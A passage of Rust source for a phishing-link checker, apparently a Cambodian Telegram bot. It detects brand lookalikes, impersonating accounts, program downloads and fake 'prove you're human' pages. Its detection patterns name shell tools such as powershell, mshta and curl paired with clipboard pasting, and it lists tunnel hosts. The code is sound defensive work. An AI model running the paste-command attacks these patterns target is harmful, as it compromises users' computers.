use std::collections::HashMap;
use std::net::{IpAddr, Ipv4Addr, SocketAddr};
use std::sync::{Arc, LazyLock, OnceLock};
use std::time::Duration;

use chrono::{DateTime, Utc};
use regex::Regex;
use reqwest::dns::{Addrs, Name, Resolve, Resolving};
use reqwest::header::{ACCEPT, CONTENT_DISPOSITION, CONTENT_ENCODING, CONTENT_TYPE, LOCATION};
use reqwest::{Client, Url, redirect};
use serde_json::Value;
use tokio::sync::OnceCell;
use tokio::time::{Instant, timeout_at};
use url::Host;

use super::abusech::AbuseCh;
use super::file::{self, FileKind};
use super::page::PageText;
use super::reputation::{SafeBrowsing, Threat};
use super::sites::{self, Kind, Site};
use super::{Check, Signal, Subject, khqr};

const MAX_REDIRECTS: usize = 5;
const NEW_DOMAIN_DAYS: i64 = 30;
const REDIRECT_BUDGET: Duration = Duration::from_secs(3);
const TOTAL_BUDGET: Duration = Duration::from_secs(4);
const RDAP_BOOTSTRAP: &str = "https://data.iana.org/rdap/dns.json";
const MAX_PAGE_BYTES: usize = 512 * 1024;
const MAX_TITLE_CHARS: usize = 80;
pub const GOVERNMENT: &str = "gov.kh";

struct Brand {
    name: &'static str,
    tokens: &'static [&'static str],
    stems: &'static [&'static str],
    misspelled: &'static [&'static str],
}

const fn brand(
    name: &'static str,
    tokens: &'static [&'static str],
    stems: &'static [&'static str],
    misspelled: &'static [&'static str],
) -> Brand {
    Brand {
        name,
        tokens,
        stems,
        misspelled,
    }
}

const BRANDS: [Brand; 15] = [
    brand(
        "ABA",
        &["aba", "ababank"],
        &["ababank", "advancebank", "advancedbank"],
        &["ababank"],
    ),
    brand(
        "ACLEDA",
        &["acleda", "acledabank"],
        &["acleda"],
        &["acleda"],
    ),
    brand("Wing", &["wing", "wingbank"], &["wingbank"], &["wingbank"]),
    brand("Bakong", &["bakong"], &["bakong"], &[]),
    brand(
        "Canadia",
        &["canadia", "canadiabank"],
        &["canadiabank"],
        &[],
    ),
    brand("Vattanac", &["vattanac"], &["vattanac"], &[]),
    brand(
        "Chip Mong",
        &["chipmongbank"],
        &["chipmongbank", "chipmongcommercial"],
        &[],
    ),
    brand("Sathapana", &["sathapana"], &["sathapana"], &[]),
    brand("Hattha", &["hattha", "hatthabank"], &["hatthabank"], &[]),
    brand("PRASAC", &["prasac"], &["prasac"], &[]),
    // "smart" and "truemoney" alone are left out: smart is a common word, truemoney.com is Thai.
    brand("Smart", &["smartaxiata"], &["smartaxiata"], &[]),
    brand("Cellcard", &["cellcard"], &["cellcard"], &[]),
    brand("Metfone", &["metfone"], &["metfone"], &[]),
    brand("TrueMoney", &[], &["truemoneykh", "truemoneycambodia"], &[]),
    brand("Telegram", &["telegram"], &["telegram"], &[]),
];

/// Brands as people's names spell them in Khmer. ស្ថាបនា alone is an ordinary word.
const KHMER_NAMES: [(&str, &str); 11] = [
    ("ABA", "អេប៊ីអេ"),
    ("ABA", "វឌ្ឍនៈអាស៊ី"),
    ("ACLEDA", "អេស៊ីលីដា"),
    ("Wing", "វីង"),
    ("Bakong", BAKONG),
    ("Canadia", "កាណាឌីយ៉ា"),
    ("Sathapana", "ធនាគារស្ថាបនា"),
    ("PRASAC", "ប្រាសាក់"),
    ("PRASAC", "ខេប៊ីប្រាសាក់"),
    ("Cellcard", "សែលកាត"),
    ("Telegram", "តេឡេក្រាម"),
];

/// Also a temple and a district, so it's the brand only with one of `BAKONG_OFFICE`.
const BAKONG: &str = "បាគង";
const BAKONG_OFFICE: [&str; 3] = ["ធនាគារ", "ជំនួយ", "ផ្លូវការ"];

/// Country endings sold to anyone, where "gov" isn't kept for the government.
const FREELY_SOLD: [&str; 9] = ["cc", "cf", "ga", "gq", "st", "su", "tk", "tv", "ws"];
const GOVERNMENT_SERVICES: [&str; 4] = ["arrival", "evisa", "visa", "immigration"];

const OFFICIAL_TELEGRAM_ACCOUNTS: [&str; 4] = ["telegram", "botfather", "telegramtips", "durov"];
/// CheckSen's own bot and channel.
const OWN_ACCOUNTS: [&str; 2] = ["checksen_bot", "checksenalerts"];
/// This bot's name as Telegram gives it, which differs on a test bot.
static OWN_BOT: OnceLock<String> = OnceLock::new();
const SUPPORT_WORDS: [&str; 16] = [
    "support",
    "help",
    "helpdesk",
    "service",
    "care",
    "admin",
    "agent",
    "verify",
    "verification",
    "cs",
    "staff",
    "team",
    "bonus",
    "gift",
    "refund",
    "loan",
];
/// What only an office is called. "Agent" isn't here: people put it next to their own name.
const OFFICE_WORDS: [&str; 31] = [
    "bank",
    "support",
    "help",
    "desk",
    "customer",
    "care",
    "official",
    "security",
    "verify",
    "verification",
    "admin",
    "call",
    "hotline",
    "helpline",
    "loan",
    "refund",
    "bonus",
    "alert",
    "department",
    "dept",
    "staff",
    "ធនាគារ",
    "ផ្លូវការ",
    "អតិថិជន",
    "ជំនួយ",
    "គាំទ្រ",
    "សន្តិសុខ",
    "សុវត្ថិភាព",
    "កម្ចី",
    "បុគ្គលិក",
    "បម្រើ",
];
/// Words an office's name may have, which small shops and workers use too.
const COMMON_OFFICE_WORDS: [&str; 17] = [
    "service",
    "online",
    "center",
    "centre",
    "team",
    "info",
    "bot",
    "kh",
    "cambodia",
    "phnompenh",
    "សេវា",
    "សេវាកម្ម",
    "ផ្នែក",
    "ក្រុមការងារ",
    "មជ្ឈមណ្ឌល",
    "កម្ពុជា",
    "ភ្នំពេញ",
];
const PAGE_BANKING_WORDS: [&str; 9] = [
    "bank",
    "login",
    "log",
    "account",
    "verify",
    "pay",
    "wallet",
    "ធនាគារ",
    "គណនី",
];

static TITLE: LazyLock<Regex> =
    LazyLock::new(|| Regex::new(r"(?is)<title[^>]*>(.*?)</title>").expect("valid regex"));
static OG_TITLE: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(r#"(?is)<meta[^>]*property=["']og:title["'][^>]*content=["']([^"']*)|<meta[^>]*content=["']([^"']*)["'][^>]*property=["']og:title"#)
        .expect("valid regex")
});
static SITE_NAME: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(r#"(?is)<meta[^>]*property=["']og:site_name["'][^>]*content=["']([^"']*)|<meta[^>]*content=["']([^"']*)["'][^>]*property=["']og:site_name"#)
        .expect("valid regex")
});
static SCRIPT: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(r"(?is)<script\b.*?</script>|<style\b.*?</style>").expect("valid regex")
});
static ROBOT_CHECK: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(r"(?i)\brobot\b|\bhuman\b|captcha|រ៉ូបូត|មនុស្សយន្ត|មនុស្សពិត").expect("valid regex")
});
static PASTE_KEYS: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(
        r"(?i)\bwin(?:dows)?(?: key| button)? ?\+ ?r\b.{0,300}(?:ctrl ?\+ ?v\b|\bpaste\b|បិទភ្ជាប់)",
    )
    .expect("valid regex")
});
static COPIED_COMMAND: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(
        r"(?is)(?:clipboard\.writeText|execCommand).{0,2000}\b(?:powershell|pwsh|mshta|curl|osascript|cmd(?:\.exe)? /c)\b|\b(?:powershell|pwsh|mshta|osascript)\b.{0,2000}(?:clipboard\.writeText|execCommand)",
    )
    .expect("valid regex")
});
static TAG: LazyLock<Regex> = LazyLock::new(|| Regex::new(r"<[^>]*>").expect("valid regex"));
static PASSWORD_INPUT: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(r#"(?i)<input[^>]*type\s*=\s*["']?password"#).expect("valid regex")
});

const BANKING_WORDS: [&str; 11] = [
    "bank", "bnk", "camb", "khmer", "asia", "online", "app", "pay", "login", "verify", "secure",
];

#[derive(Debug, Clone)]
pub struct LinkInfo {
    pub host: String,
    pub redirected_to: Option<String>,
    pub age_days: Option<i64>,
    pub site: Option<&'static Site>,
    pub title: Option<String>,
    /// Found inside a file rather than sent as a link.
    pub in_file: bool,
    /// Its page was opened, but not read to the end.
    pub unread: bool,
}

#[derive(Debug, Default, PartialEq)]
struct Page {
    og_title: Option<String>,
    title: Option<String>,
    site_name: Option<String>,
    asks_password: bool,
    tells_to_paste: bool,
    /// What the link downloads, when it's a program rather than a page.
    program: Option<FileKind>,
    /// The site answered with an error, something else than a page, or more than was read.
    unread: bool,
}

/// Programs people get tricked into downloading; `.com` and `.js` are left out because ordinary paths end in them.
const PROGRAM_EXTENSIONS: &[&str] = &[
    "apk",
    "xapk",
    "apks",
    "exe",
    "scr",
    "msi",
    "bat",
    "cmd",
    "vbs",
    "ps1",
    "hta",
    "jar",
    "dmg",
    "iso",
    "lnk",
    "apkm",
    "msix",
    "appinstaller",
    "vbe",
    "wsf",
    "chm",
    "jnlp",
    "pyzw",
    "vhd",
    "vhdx",
    "rdp",
    "mobileconfig",
];

/// Services that put a page running on someone's own computer online for a while.
const TUNNELS: &[&str] = &[
    "trycloudflare.com",
    "ngrok.io",
    "ngrok.app",
    "ngrok.dev",
    "ngrok-free.app",
    "ngrok-free.dev",
    "loca.lt",
    "serveo.net",
    "lhr.life",
    "localhost.run",
    "devtunnels.ms",
];

#[derive(Clone, Copy, PartialEq)]
enum Visit {
    No,
    Open,
    Read,
}

static DOWNLOAD_NAME: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(r#"(?i)filename\*?\s*=\s*(?:utf-8'[^']*')?"?([^";]+)"#).expect("valid regex")
});

pub struct LinkChecker {
    /// None in an offline checker, so it has nothing to open a connection with.
    outside: Option<Outside>,
}

struct Outside {
    http: Client,
    rdap_servers: OnceCell<HashMap<String, Url>>,
    safe_browsing: Option<SafeBrowsing>,
    abusech: Option<Arc<AbuseCh>>,
}

/// What a link's last page and the outside lookups gave away.
#[derive(Default)]
struct Found {
    age_days: Option<i64>,
    page: Option<(Page, Option<PageText>)>,
    threat: Option<Threat>,
    malware_link: Option<bool>,
}

impl LinkChecker {
    pub fn new() -> reqwest::Result<Self> {
        Self::build(PublicOnly)
    }

    /// Judges a link by its own text alone, and never connects to anything.
    pub fn offline() -> reqwest::Result<Self> {
        Ok(Self { outside: None })
    }

    /// Any resolver but `PublicOnly` could let a link reach a private address.
    #[doc(hidden)]
    pub fn with_resolver_for_tests(resolver: impl Resolve + 'static) -> reqwest::Result<Self> {
        Self::build(resolver)
    }

    fn build(resolver: impl Resolve + 'static) -> reqwest::Result<Self> {
        let http = Client::builder()
            .redirect(redirect::Policy::none())
            .no_proxy()
            .timeout(Duration::from_secs(2))
            .user_agent(concat!("CheckSen/", env!("CARGO_PKG_VERSION")))
            .dns_resolver(Arc::new(resolver))
            .build()?;
        Ok(Self {
            outside: Some(Outside {
                http,
                rdap_servers: OnceCell::new(),
                safe_browsing: None,
                abusech: None,
            }),
        })
    }

    pub fn with_abusech(mut self, abusech: Option<Arc<AbuseCh>>) -> Self {
        if let Some(outside) = &mut self.outside {
            outside.abusech = abusech;
        }
        self
    }

    pub fn with_safe_browsing(mut self, safe_browsing: Option<SafeBrowsing>) -> Self {
        if let Some(outside) = &mut self.outside {
            outside.safe_browsing = safe_browsing;
        }
        self
    }

    pub async fn check(&self, url: Url) -> Check {
        self.check_url(url, Visit::Open).await.0
    }

    /// `check`, plus the text of a page that could be anyone's. Only for a link someone asked
    /// about, since the text is meant for the model.
    pub async fn check_and_read(&self, url: Url) -> (Check, Option<PageText>) {
        self.check_url(url, Visit::Read).await
    }

    /// For links found inside files: nothing is opened, so one-time links in private documents aren't used up.
    pub async fn check_without_visiting(&self, url: Url) -> Check {
        self.check_url(url, Visit::No).await.0
    }

    async fn check_url(&self, url: Url, how: Visit) -> (Check, Option<PageText>) {
        let start = Instant::now();
        let visit = how != Visit::No;
        let mut chain = match destination(&url) {
            Some(end) => vec![url, end],
            None => vec![url],
        };
        if visit
            && let Some(outside) = &self.outside
            && let Some(end) = chain.pop()
        {
            chain.extend(outside.follow_redirects(end, start + REDIRECT_BUDGET).await);
        }
        let first = &chain[0];
        let last = &chain[chain.len() - 1];

        let mut signals = Vec::new();
        let named = chain
            .iter()
            .filter_map(Url::domain)
            .flat_map(lookalike_signals);
        for signal in chain.iter().flat_map(url_signals).chain(named) {
            if !signals.contains(&signal) {
                signals.push(signal);
            }
        }

        let final_host = last.host_str().unwrap_or_default();
        let site = sites::identify(final_host);
        let Found {
            age_days,
            page,
            threat,
            malware_link,
        } = match &self.outside {
            Some(outside) => outside.look_up(&chain, site, how, start).await,
            None => Found::default(),
        };
        if malware_link == Some(true) {
            signals.push(Signal::KnownMalwareLink);
        }
        if let Some(threat) = threat {
            signals.push(Signal::KnownBadSite(threat));
        }
        if is_new_domain(age_days) {
            signals.push(Signal::NewDomain);
        }
        let (page, text) = page.unwrap_or_default();
        let by_anyone = site.is_none_or(|site| site.kind.titles_by_anyone());
        let program = page.program.or_else(|| program_in_path(last));
        if let Some(kind) = program.filter(|_| site.is_none_or(|site| site.kind.has_public_pages()))
        {
            signals.push(Signal::DownloadsProgram(kind));
        }
        if by_anyone {
            signals.extend(page_signals(&page, &signals));
        }
        let unread = page.unread && by_anyone;
        let title = page
            .og_title
            .or(page.title)
            .or(page.site_name)
            .filter(|title| site.is_none_or(|site| !title.eq_ignore_ascii_case(site.name)));

        let host = first.host_str().unwrap_or_default().to_owned();
        let check = Check {
            subject: Subject::Link(LinkInfo {
                redirected_to: (final_host != host).then(|| final_host.to_owned()),
                host,
                age_days,
                site,
                title,
                in_file: !visit,
                unread,
            }),
            signals,
        };
        (check, text)
    }
}

impl Outside {
    async fn look_up(
        &self,
        chain: &[Url],
        site: Option<&'static Site>,
        how: Visit,
        start: Instant,
    ) -> Found {
        let visit = how != Visit::No;
        let last = &chain[chain.len() - 1];
        // Queries in private documents can hold tokens, and lookups work on the host and path.
        let mut sent = chain.to_vec();
        if !visit {
            sent.iter_mut().for_each(strip_private);
        }
        let deadline = start + TOTAL_BUDGET;
        let (age_days, page, threat, malware_link) = tokio::join!(
            async {
                let domain = last.domain()?;
                timeout_at(deadline, self.domain_age_days(domain))
                    .await
                    .ok()
                    .flatten()
            },
            async {
                // Banks, email and login sites are never opened, so one-time links aren't used up.
                if !visit || site.is_some_and(|site| !site.kind.has_public_pages()) {
                    return None;
                }
                let by_anyone = site.is_none_or(|site| site.kind.titles_by_anyone());
                let read = how == Visit::Read && by_anyone;
                Some(self.fetch_page(last, read, deadline).await)
            },
            async {
                let safe_browsing = self.safe_browsing.as_ref()?;
                match timeout_at(deadline, safe_browsing.lookup(&sent)).await {
                    Ok(Ok(threat)) => threat,
                    Ok(Err(error)) => {
                        tracing::warn!(%error, "Safe Browsing lookup failed");
                        None
                    }
                    Err(_) => {
                        tracing::warn!("Safe Browsing lookup timed out");
                        None
                    }
                }
            },
            async {
                // Bank and email links can hold one-time tokens, and these sites don't host malware.
                if site.is_some_and(|site| !site.kind.has_public_pages()) {
                    return None;
                }
                let abusech = self.abusech.as_ref()?;
                match timeout_at(deadline, abusech.known_link(&sent)).await {
                    Ok(Ok(listed)) => Some(listed),
                    Ok(Err(error)) => {
                        tracing::warn!(%error, "URLhaus lookup failed");
                        None
                    }
                    Err(_) => {
                        tracing::warn!("URLhaus lookup timed out");
                        None
                    }
                }
            }
        );
        Found {
            age_days,
            page,
            threat,
            malware_link,
        }
    }

    async fn follow_redirects(&self, url: Url, deadline: Instant) -> Vec<Url> {
        let mut chain = vec![url];
        while chain.len() <= MAX_REDIRECTS {
            let current = &chain[chain.len() - 1];
            if !is_fetchable(current) {
                break;
            }
            let next = timeout_at(deadline, next_hop(&self.http, current))
                .await
                .ok()
                .flatten();
            match next {
                Some(next) => chain.push(next),
                None => break,
            }
        }
        chain
    }

    async fn fetch_page(
        &self,
        url: &Url,
        read: bool,
        deadline: Instant,
    ) -> (Page, Option<PageText>) {
        let nothing = Page {
            unread: true,
            ..Page::default()
        };
        if !is_fetchable(url) {
            return (nothing, None);
        }
        let request = self.http.get(url.clone()).header(ACCEPT, "text/html");
        let Ok(Ok(mut response)) = timeout_at(deadline, request.send()).await else {
            return (nothing, None);
        };
        let content_type = response
            .headers()
            .get(CONTENT_TYPE)
            .and_then(|value| value.to_str().ok())
            .unwrap_or_default()
            .to_ascii_lowercase();
        let disposition = response
            .headers()
            .get(CONTENT_DISPOSITION)
            .map(|value| String::from_utf8_lossy(value.as_bytes()).into_owned())
            .unwrap_or_default();
        let status = response.status();
        let program = downloaded(&content_type, &disposition).filter(|_| status.is_success());
        if program.is_some() {
            let page = Page {
                program,
                ..Page::default()
            };
            return (page, None);
        }
        // Browsers show error pages too, and guess the type when there is none.
        if status.is_redirection() || !(content_type.is_empty() || content_type.contains("html")) {
            return (nothing, None);
        }
        let compressed = response
            .headers()
            .get_all(CONTENT_ENCODING)
            .iter()
            .any(|value| !value.is_empty() && !value.as_bytes().eq_ignore_ascii_case(b"identity"));
        if compressed {
            return (nothing, None);
        }
        let mut body = Vec::new();
        let whole = loop {
            match timeout_at(deadline, response.chunk()).await {
                Ok(Ok(Some(chunk))) => body.extend_from_slice(&chunk),
                Ok(Ok(None)) => break true,
                _ => break false,
            }
            if body.len() >= MAX_PAGE_BYTES {
                break false;
            }
        };
        // UTF-16 is full of zero bytes; browsers look past a stray one.
        let size = body.len();
        body.retain(|byte| *byte != 0);
        if (size - body.len()) * 10 > size {
            return (nothing, None);
        }
        let html = String::from_utf8_lossy(&body);
        let (text, all) = match read {
            true => PageText::read(&html),
            false => (None, true),
        };
        let page = Page {
            unread: !(status.is_success() && whole && all),
            ..parse_page(&html)
        };
        (page, text)
    }

    async fn domain_age_days(&self, host: &str) -> Option<i64> {
        let domain = psl::domain_str(host)?;
        let servers = self
            .rdap_servers
            .get_or_try_init(|| self.fetch_rdap_servers())
            .await
            .ok()?;
        let tld = domain.rsplit('.').next()?;
        let url = servers.get(tld)?.join(&format!("domain/{domain}")).ok()?;
        let response = self
            .http
            .get(url)
            .header(ACCEPT, "application/rdap+json")
            .send()
            .await
            .ok()?;
        let registered = registration_date(&response.bytes().await.ok()?)?;
        Some((Utc::now() - registered).num_days())
    }

    async fn fetch_rdap_servers(&self) -> anyhow::Result<HashMap<String, Url>> {
        let response = self.http.get(RDAP_BOOTSTRAP).send().await?;
        let body = response.error_for_status()?.bytes().await?;
        parse_rdap_bootstrap(&body).ok_or_else(|| anyhow::anyhow!("invalid RDAP bootstrap"))
    }
}

fn parse_page(html: &str) -> Page {
    let capture = |regex: &Regex| {
        regex
            .captures(html)
            .and_then(|captures| captures.iter().skip(1).flatten().next())
            .map(|text| clean_text(text.as_str()))
            .filter(|text| !text.is_empty())
    };
    Page {
        og_title: capture(&OG_TITLE),
        title: capture(&TITLE),
        site_name: capture(&SITE_NAME),
        asks_password: PASSWORD_INPUT.is_match(html),
        tells_to_paste: tells_to_paste(html),
        program: None,
        unread: false,
    }
}

/// The fake "prove you're human" page; tutorials mention the same keys without the robot check.
fn tells_to_paste(html: &str) -> bool {
    let visible = SCRIPT.replace_all(html, " ");
    let visible = TAG.replace_all(&visible, " ").replace("&nbsp;", " ");
    let visible = visible.split_whitespace().collect::<Vec<_>>().join(" ");
    ROBOT_CHECK.is_match(&visible)
        && (PASTE_KEYS.is_match(&visible) || COPIED_COMMAND.is_match(html))
}

fn clean_text(text: &str) -> String {
    let text = text
        .replace("&amp;", "&")
        .replace("&quot;", "\"")
        .replace("&#39;", "'")
        .replace("&lt;", "<")
        .replace("&gt;", ">")
        .replace("&nbsp;", " ");
    let joined = text.split_whitespace().collect::<Vec<_>>().join(" ");
    if joined.chars().count() > MAX_TITLE_CHARS {
        joined.chars().take(MAX_TITLE_CHARS).collect::<String>() + "…"
    } else {
        joined
    }
}

/// A saved web page's brand claim and password field, judged the same way as a site's.
pub fn html_signals(html: &str) -> Vec<Signal> {
    page_signals(&parse_page(html), &[])
}

fn program_in_path(url: &Url) -> Option<FileKind> {
    let program = |name: &str| {
        let extension = name.rsplit_once('.')?.1.to_ascii_lowercase();
        PROGRAM_EXTENSIONS
            .contains(&extension.as_str())
            .then(|| file::kind_from_name(name))
            .flatten()
    };
    let in_path = url
        .path_segments()
        .and_then(|parts| parts.rev().find(|part| !part.is_empty()))
        .and_then(program);
    in_path.or_else(|| {
        url.query_pairs()
            .filter(|(key, _)| {
                matches!(
                    key.to_ascii_lowercase().as_str(),
                    "file" | "filename" | "file_name" | "name" | "download" | "path"
                )
            })
            .find_map(|(_, value)| program(&value))
    })
}

fn page_signals(page: &Page, found: &[Signal]) -> Vec<Signal> {
    let mut signals = Vec::new();
    let claimed = [&page.og_title, &page.title, &page.site_name]
        .into_iter()
        .flatten()
        .find_map(|text| claimed_brand(text));
    if let Some(brand) = claimed.filter(|brand| !found.contains(&Signal::Lookalike(brand))) {
        signals.push(Signal::BrandClaim(brand));
    }
    if page.asks_password {
        signals.push(Signal::PasswordPage);
    }
    if page.tells_to_paste {
        signals.push(Signal::PasteCommand);
    }
    signals
}

/// A brand named in page text; short names like "Wing" count only next to a banking word.
fn claimed_brand(text: &str) -> Option<&'static str> {
    named_brand(text, false)
}

/// A brand named in an app's file name, like "ABA Mobile.apk"; any brand word counts.
pub fn app_brand(file_name: &str) -> Option<&'static str> {
    named_brand(file_name, true)
}

fn named_brand(text: &str, any_word: bool) -> Option<&'static str> {
    let lower = text.to_lowercase();
    let words: Vec<&str> = lower
        .split(|c: char| !c.is_alphanumeric() && !('\u{1780}'..='\u{17FF}').contains(&c))
        .filter(|word| !word.is_empty())
        .collect();
    let banking = any_word
        || words.iter().any(|word| {
            PAGE_BANKING_WORDS
                .iter()
                .any(|banking| word.starts_with(banking))
        });
    BRANDS
        .iter()
        .find(|brand| {
            words.iter().any(|word| brand.stems.contains(word))
                || banking && words.iter().any(|word| brand.tokens.contains(word))
        })
        .map(|brand| brand.name)
}

/// Telegram's own accounts, which can't be reported.
pub fn is_official_telegram(username: &str) -> bool {
    OFFICIAL_TELEGRAM_ACCOUNTS.contains(&username.to_ascii_lowercase().as_str())
}

pub fn set_own_bot(username: &str) {
    let _ = OWN_BOT.set(username.to_owned());
}

fn is_own(username: &str, bot: Option<&str>) -> bool {
    let mut own = OWN_ACCOUNTS.into_iter().chain(bot);
    own.any(|own| own.eq_ignore_ascii_case(username))
}

pub fn is_own_account(username: &str) -> bool {
    is_own(username, OWN_BOT.get().map(String::as_str))
}

fn copies_checksen(username: &str, bot: Option<&str>) -> bool {
    let plain: String = username
        .chars()
        .filter(|c| *c != '_')
        .map(|c| match c {
            '3' => 'e',
            '5' => 's',
            _ => c.to_ascii_lowercase(),
        })
        .collect();
    (plain.contains("checksen") || plain.contains("cheksen")) && !is_own(username, bot)
}

/// The account a Telegram link opens, like t.me/NAME, t.me/s/NAME or NAME.t.me.
fn telegram_name(url: &Url) -> Option<&str> {
    let host = url.host_str()?;
    if let Some(name) = host.strip_suffix(".t.me") {
        return Some(name);
    }
    if !matches!(host, "t.me" | "telegram.me" | "telegram.dog") {
        return None;
    }
    let mut parts = url.path_segments()?;
    parts.next().and_then(|first| match first {
        "s" => parts.next(),
        name => Some(name),
    })
}

/// Whom a Telegram username pretends to be: this bot, or a brand's support.
pub fn copied_brand(username: &str) -> Option<&'static str> {
    is_copycat(username)
        .then_some("CheckSen")
        .or_else(|| impersonated_brand(username))
}

/// Whether a Telegram username pretends to be this bot or its channel.
fn is_copycat(username: &str) -> bool {
    copies_checksen(username, OWN_BOT.get().map(String::as_str))
}

/// The brand a support-style Telegram username pretends to be, like @ABA_Support_KH.
pub fn impersonated_brand(username: &str) -> Option<&'static str> {
    let lower = username.to_ascii_lowercase();
    if OFFICIAL_TELEGRAM_ACCOUNTS.contains(&lower.as_str()) {
        return None;
    }
    let tokens: Vec<&str> = lower.split('_').filter(|token| !token.is_empty()).collect();
    let joined = tokens.concat();
    let supportish = tokens.iter().any(|token| SUPPORT_WORDS.contains(token))
        || SUPPORT_WORDS
            .iter()
            .any(|word| word.len() > 3 && joined.contains(word));
    if !supportish {
        return None;
    }
    BRANDS
        .iter()
        .find(|brand| {
            tokens.iter().any(|token| brand.tokens.contains(token))
                || brand.stems.iter().any(|stem| joined.contains(stem))
        })
        .map(|brand| brand.name)
}

/// The brand in a name made only of the brand and office words, like "ABA Bank" or "Wing Support".
pub fn office_brand(name: &str) -> Option<&'static str> {
    const BRAND: usize = 1;
    const OFFICE: usize = 2;
    let letters: String = name
        .to_lowercase()
        .chars()
        // Khmer signs aren't letters, but tell words apart.
        .filter(|c| c.is_alphabetic() || ('\u{17B4}'..='\u{17D3}').contains(c))
        .collect();
    if letters.contains(BAKONG) && !BAKONG_OFFICE.iter().any(|word| letters.contains(word)) {
        return None;
    }
    let is_office = |brand: &&Brand| {
        let in_khmer = KHMER_NAMES
            .iter()
            .filter(|(name, _)| *name == brand.name)
            .map(|(_, word)| word);
        let brand_words = brand.tokens.iter().chain(brand.stems).chain(in_khmer);
        let words: Vec<(&str, usize)> = brand_words
            .map(|word| {
                let is_bank = word.contains("bank") || word.contains("ធនាគារ");
                (*word, if is_bank { BRAND | OFFICE } else { BRAND })
            })
            .chain(OFFICE_WORDS.map(|word| (word, OFFICE)))
            .chain(COMMON_OFFICE_WORDS.map(|word| (word, 0)))
            .collect();
        // For each place a word can start, what the words before it can add up to.
        let mut found = vec![[false; 4]; letters.len() + 1];
        found[0][0] = true;
        for start in 0..letters.len() {
            let before = found[start];
            if before == [false; 4] {
                continue;
            }
            for (word, adds) in &words {
                let Some(rest) = letters[start..].strip_prefix(word) else {
                    continue;
                };
                let end = start + word.len();
                let plural = rest.starts_with('s').then_some(end + 1);
                for end in [Some(end), plural].into_iter().flatten() {
                    for seen in (0..4).filter(|&seen| before[seen]) {
                        found[end][seen | adds] = true;
                    }
                }
            }
        }
        found[letters.len()][BRAND | OFFICE]
    };
    BRANDS.iter().find(is_office).map(|brand| brand.name)
}

const TELEGRAM_LOGIN: &str = "https://t.me/login?token";

/// What the address itself gives away, before anything is looked up.
pub(super) fn url_signals(url: &Url) -> Vec<Signal> {
    let mut signals = Vec::new();
    // Browsers drop what's before the "@", so "ababank.com@evil.example" opens evil.example.
    if url.username().contains('.') {
        signals.push(Signal::DisguisedLink);
    }
    if url.as_str() == TELEGRAM_LOGIN {
        signals.push(Signal::TelegramTakeover);
    }
    match url.host() {
        Some(Host::Ipv4(ip)) if is_public(ip.into()) => signals.push(Signal::BareAddress),
        Some(Host::Ipv6(ip)) if is_public(ip.into()) => signals.push(Signal::BareAddress),
        Some(Host::Domain(host)) => {
            let first = url.path_segments().and_then(|mut parts| parts.next());
            if TUNNELS.iter().any(|tunnel| {
                host.strip_suffix(tunnel)
                    .is_some_and(|rest| rest.ends_with('.'))
            }) {
                signals.push(Signal::TemporarySite);
            } else if matches!(host, "t.me" | "telegram.me")
                && matches!(first, Some("proxy" | "socks"))
            {
                signals.push(Signal::TelegramProxy);
            } else if let Some(brand) = telegram_name(url).and_then(copied_brand) {
                signals.push(Signal::ImpersonatedAccount(brand));
            }
        }
        _ => {}
    }
    signals
}

/// Whether a link's visible text names a different site from the one it opens.
pub fn shows_other_site(shown: &str, real: &Url) -> bool {
    let shown = shown.trim();
    if shown.contains(char::is_whitespace) {
        return false;
    }
    let spelled_out = shown.contains("://") || shown.starts_with("www.");
    let Some(shown) = parse_http_url(shown).or_else(|| parse_http_url(&format!("http://{shown}")))
    else {
        return false;
    };
    let (Some(shown), Some(real)) = (shown.domain(), real.host_str()) else {
        return false;
    };
    let (shown_site, real_site) = (sites::identify(shown), sites::identify(real));
    let same_owner = shown_site
        .zip(real_site)
        .is_some_and(|(shown, real)| shown.name == real.name);
    // "setup.zip" is a file name as often as an address, so a bare name must be a known site.
    (spelled_out || shown_site.is_some())
        && !same_owner
        && psl::domain_str(shown).unwrap_or(shown) != psl::domain_str(real).unwrap_or(real)
}

/// The program a response downloads, from its type or the file name it gives.
fn downloaded(content_type: &str, disposition: &str) -> Option<FileKind> {
    let name = DOWNLOAD_NAME
        .captures(disposition)
        .and_then(|captures| file::kind_from_name(captures[1].trim()));
    file::kind_from_mime(content_type.split(';').next().unwrap_or_default().trim())
        .into_iter()
        .chain(name)
        .find(|&kind| file::is_program(kind))
}

/// Where a link redirects. Some sites only answer a full request, which banks and logins never get.
async fn next_hop(http: &Client, url: &Url) -> Option<Url> {
    let mut response = http.head(url.clone()).send().await.ok()?;
    let status = response.status();
    let open = url
        .host_str()
        .and_then(sites::identify)
        .is_none_or(|site| site.kind.has_public_pages() || site.kind == Kind::Shortener);
    if open && (status.is_client_error() || status.is_server_error()) {
        response = http.get(url.clone()).send().await.ok()?;
    }
    if !response.status().is_redirection() {
        return None;
    }
    let location = response.headers().get(LOCATION)?.to_str().ok()?;
    let next = url.join(location).ok()?;
    telegram_redirect(&next).or_else(|| Some(next).filter(|next| next.host().is_some()))
}

fn strip_private(url: &mut Url) {
    url.set_query(None);
    url.set_fragment(None);
    let _ = url.set_username("");
    let _ = url.set_password(None);
}

/// Where a big site's "you are leaving" link goes, so its own name doesn't vouch for it.
fn destination(url: &Url) -> Option<Url> {
    let host = url.host_str()?;
    let path = url.path();
    let google = psl::domain_str(host).is_some_and(|domain| domain.starts_with("google."));
    if google && let Some(page) = path.strip_prefix("/amp/s/") {
        return parse_http_url(&format!("https://{page}"));
    }
    let keys: &[&str] = match host.strip_prefix("www.").unwrap_or(host) {
        _ if google && path == "/url" => &["q", "url"],
        "l.facebook.com" | "lm.facebook.com" | "l.instagram.com" | "l.messenger.com" => &["u"],
        "youtube.com" | "m.youtube.com" if path == "/redirect" => &["q"],
        "linkedin.com" if path == "/redir/redirect" || path == "/safety/go" => &["url"],
        "t.me" if path == "/iv" => &["url"],
        _ => return None,
    };
    url.query_pairs()
        .filter(|(key, _)| keys.contains(&key.as_ref()))
        .find_map(|(_, value)| parse_http_url(&value))
}

/// A link that needs its own check even next to another one from the same site.
pub fn stands_out(url: &Url) -> bool {
